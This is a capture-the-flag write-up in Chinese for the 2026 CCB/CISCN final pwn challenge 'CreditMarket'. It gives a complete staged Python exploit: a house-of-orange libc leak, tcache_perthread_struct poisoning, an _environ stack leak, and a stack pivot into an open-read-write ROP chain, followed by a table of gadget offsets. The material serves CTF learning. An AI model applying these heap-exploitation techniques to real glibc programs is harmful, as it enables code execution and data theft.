---
赛事: 第三届「长城杯」网数智安全大赛（防护赛）· 第十九届 CISCN 创新实践能力赛 · 总决赛
年份: 2026
阶段: 决赛
题目: CreditMarket（二进制名 `shop`）
方向: Pwn（堆利用，GLIBC 2.43 · house of orange + tcache_perthread_struct + 栈迁移）
来源: https://foxmiao.fun/posts/ccb/2026-ccb决赛-creditmarket-wp高版本glibc学习/（foxmiao，2026-05-01）
抓取时间: 2026-12-13
完整度: 完整
---

# CreditMarket（二进制名 `shop`）

> **与 `题目\shop\` 的关系**：同一道题、同一个二进制（两份 exp 都写 `file_name = "./shop"`），
> 但两位作者走了**完全不同的利用路线**，且互相印证关键常量：
> libc 2.43、unsorted bin fd 偏移 `0x212AC8`、`main_arena = 0x212ac0`。
> `shop` 目录记 GeekCmore 的「伪造 unsorted + 劫持 `tcache_perthread_struct` + 泄 stack 迁 ORW」；
> 本目录记 foxmiao 的「house of orange 改 top size + 一次 free 反推 heap + 打 `_environ` 改返回地址」。

## 一、glibc 2.43 前置知识

详细机制变更见 `决赛\GLIBC_2.41-2.43_堆机制变更札记.md`。本题直接用到的四条：

1. **2.41 起 small chunk 直接进 smallbin**，不再经 unsorted → 填满 tcache 拿 unsorted 的老路失效；
2. **2.42 补全 unsorted → largebin 双向链表检查** → **largebin attack 已死**；
3. **2.42 删 `counts[]` 改 `num_slots[]`** → 打 `tcache_perthread_struct` 时**不用伪造计数，只要 `entries` 非 0**；
4. **2.43 首次 malloc/calloc 不初始化 tcache，改由 free 初始化** → `tcache_perthread_struct` 不再是 `slot_0_chunk`。

## 二、漏洞

经典增删改查程序：

- **`edit` 能造成 `0x40` 的堆溢出**；
- **未补 `\x00`** → `show` 时能**越界读**。

### 真正的难点：操作次数限制

逆向得：

| 操作 | 次数上限 |
|---|---|
| `add` | 8 |
| `edit` | 8 |
| `show` | 3 |
| `delete` | **1** |

以及程序用 **`calloc`** —— 不是因为「calloc 不从 tcache 取块」（2.41 起会取），
而是因为 **`calloc` 会把内存清零**。

**只有一次 free** ⇒ 无法用「打 tcache next 实现多次任意地址读写」的老路。

## 三、思路

```text
house of orange 改 Top size，申请更大 chunk 让 old top 走 _int_free_chunk 进 unsorted -> 泄 libc
-> 复用这唯一一次 free 进 tcache 的 chunk：用 next 还原并泄 heap 基址
-> 再用 next 向 tcache_perthread_struct 的 entries 投毒
-> 拿到任意地址申请 -> 泄 _environ 得 stack
-> 改返回地址为 leave;ret，栈迁移到堆上 ORW
```

为什么不能打 house of apple（IO 流）：**程序退出走 POSIX 封装的 `_exit`，打印全用 `write`**，
libc 根本进不到刷新 IO 流的路径。

为什么出题给 **3 次 show**：暗示要打 `_environ`（本题没有显式泄 PIE 的办法）。
两次任意地址读写（一次读 `environ`，一次改返回地址）是刚需，而 `delete` 只有一次 ——
`tcache_perthread_struct` 正好补上这个缺口：向对应 size 的 `entries` 写入目标指针，
重构 tcache 后缺乏安全检查，就能**无限次任意地址申请**。

## 四、exp 分段

### 阶段 1：house of orange 泄 libc

```python
add(4, 0x200)
add(3, 0x28)
dell(3)
add(0, 0x38)
edit(0, b"A" * 0x38 + p64(0xA81))   # 改 top size
add(1, 0xCE0)                        # 申请超过伪造 top -> old top 走 _int_free_chunk 进 unsorted
edit(0, b"A" * 0x40)
put(0)                               # 越界读
ru(b"A" * 0x40)
libc_base = uu64(rc(6)) - 0x212AC8
```

### 阶段 2：泄 heap base

```python
edit(4, b"a" * 0x210)
put(4)
ru(b"a" * 0x210)
heap_base = uu64(rc(5)) << 12        # 取 safe-linking 后的高位
```

> 原本想「calloc 一个更大块让 old top 进 largebin 泄 heap」，但会**超出 add 的 8 次限制**，
> 所以改走上面这条路。

### 阶段 3：ORW 链 + 向 tcache 投毒

```python
flag_addr = heap_base + 0x300
pop_rdi   = libc_base + 0x11BCFA
pop_rsi   = libc_base + 0x5C2E7
pop_rdx   = libc_base + 0xE87BD
open_addr = libc_base + libc.sym["open"]
read_addr = libc_base + libc.sym["read"]
write_addr = libc_base + libc.sym["write"]

orw  = p64(0) + p64(libc_base + 0x0289FE)      # ret 对齐
orw += p64(pop_rdi) + p64(flag_addr) + p64(pop_rsi) + p64(0) + p64(open_addr)
orw += p64(pop_rdi) + p64(3) + p64(pop_rsi) + p64(heap_base + 0x20) + \
       p64(pop_rdx) + p64(0x20) + p64(read_addr)
orw += p64(pop_rdi) + p64(1) + p64(pop_rsi) + p64(heap_base + 0x20) + \
       p64(pop_rdx) + p64(0x20) + p64(write_addr)

def safe(a, b):        # tcache safe-linking 编码
    return b ^ (a >> 12)

edit(4,
     b"a" * 0x100 + orw + b"a" * (0x100 - len(orw))
     + p64(0) + p64(0x31)
     + p64(safe(heap_base + 0x210,          # 当前 tcache 块地址
                0x2F0 + heap_base)))        # entries 数组地址
add(5, 0x20)
add(6, 0x20)
```

### 阶段 4：泄 `_environ` 得 stack

```python
edit(6, p64(libc_base + libc.sym["_environ"] - 0x38))   # 注意 -0x38
add(7, 0x20)
edit(7, b"a" * 0x38)
put(7)
ru(b"a" * 0x38)
stack = uu64(rc(6))
ret_addr = stack - 0x218 - 0x30
```

### 阶段 5：栈迁移 + ORW

```python
edit(6, p64(ret_addr) + p64(0) + b"/flag\x00\x00\x00")
add(2, 0x20)
edit(2, p64(heap_base + 0x110) + p64(libc_base + 0x29BB0))   # leave; ret
sh()
```

## 五、三个踩坑点（作者原文解释）

### 1. 为什么泄 `environ` 要申请 `_environ - 0x38`

- `calloc` **会清零内存**，所以必须把堆放在更前方、不会污染到 `environ` 的位置；
- 同时要满足申请地址的 **16 字节对齐**。
- ⇒ `- 0x38`。

### 2. 为什么用栈迁移，而不是申请大 tcache 块直接往返回地址写 ORW

- `calloc` **清零**；
- 程序增删改查的**栈帧大小大致相同**，用大 size 很容易在 `add` 时就炸栈；
- ⇒ 用**最小 size**，让栈上被清零的部分尽可能少，再靠栈迁移把执行流带到堆上。

### 3. `ret_addr` 怎么选

- 随意在栈上选地址 `calloc` 极易在 `add` 时炸栈；
- 要选**`add` 不会用到、但 `edit` 会用到**的栈地址，
  这样最后一次 `edit` 写栈迁移 gadget 时就能直接在 `edit` 里劫持；
- 目标就是 `edit` 中 `__libc_read` 调用 `SYSCALL_CANCEL` 的栈帧。

调试结论：`add` 的栈帧不会增长到 `0x7ffc2fe0cca0`（某次 ASLR 结果）以下，
所以篡改 Saved RBP 为「ORW 链 - 0x8」的位置，再把返回地址改为 `leave; ret`，即可完成迁移。

> 作者自述：堆风水与利用链调了将近一个通宵，很多坑先读高版本 glibc 源码就能避开。

## 六、Flag

作者截图显示拿到 flag，**但正文未贴 flag 字面值**。本整理如实标注，**不臆造**。

## 七、关键常量

| 项 | 值 |
|---|---|
| unsorted bin fd 偏移 | `0x212AC8` |
| `main_arena` | `0x212ac0` |
| 操作次数 | `add` 8 / `edit` 8 / `show` 3 / `delete` 1 |
| `pop_rdi` | `libc + 0x11BCFA` |
| `pop_rsi` | `libc + 0x5C2E7` |
| `pop_rdx` | `libc + 0xE87BD` |
| 对齐用 `ret` | `libc + 0x0289FE` |
| `leave; ret` | `libc + 0x29BB0` |
| `_environ` 读取偏移 | `-0x38` |
| 栈帧偏移 | `ret_addr = stack - 0x218 - 0x30` |

## 参考

- <https://foxmiao.fun/posts/ccb/2026-ccb决赛-creditmarket-wp高版本glibc学习/>
- <https://jia.je/kb/software/glibc_allocator.html#tcache-thread-local-cache>
- 同题另一路线：`题目\shop\shop_WP.md`（GeekCmore，先知 92081）
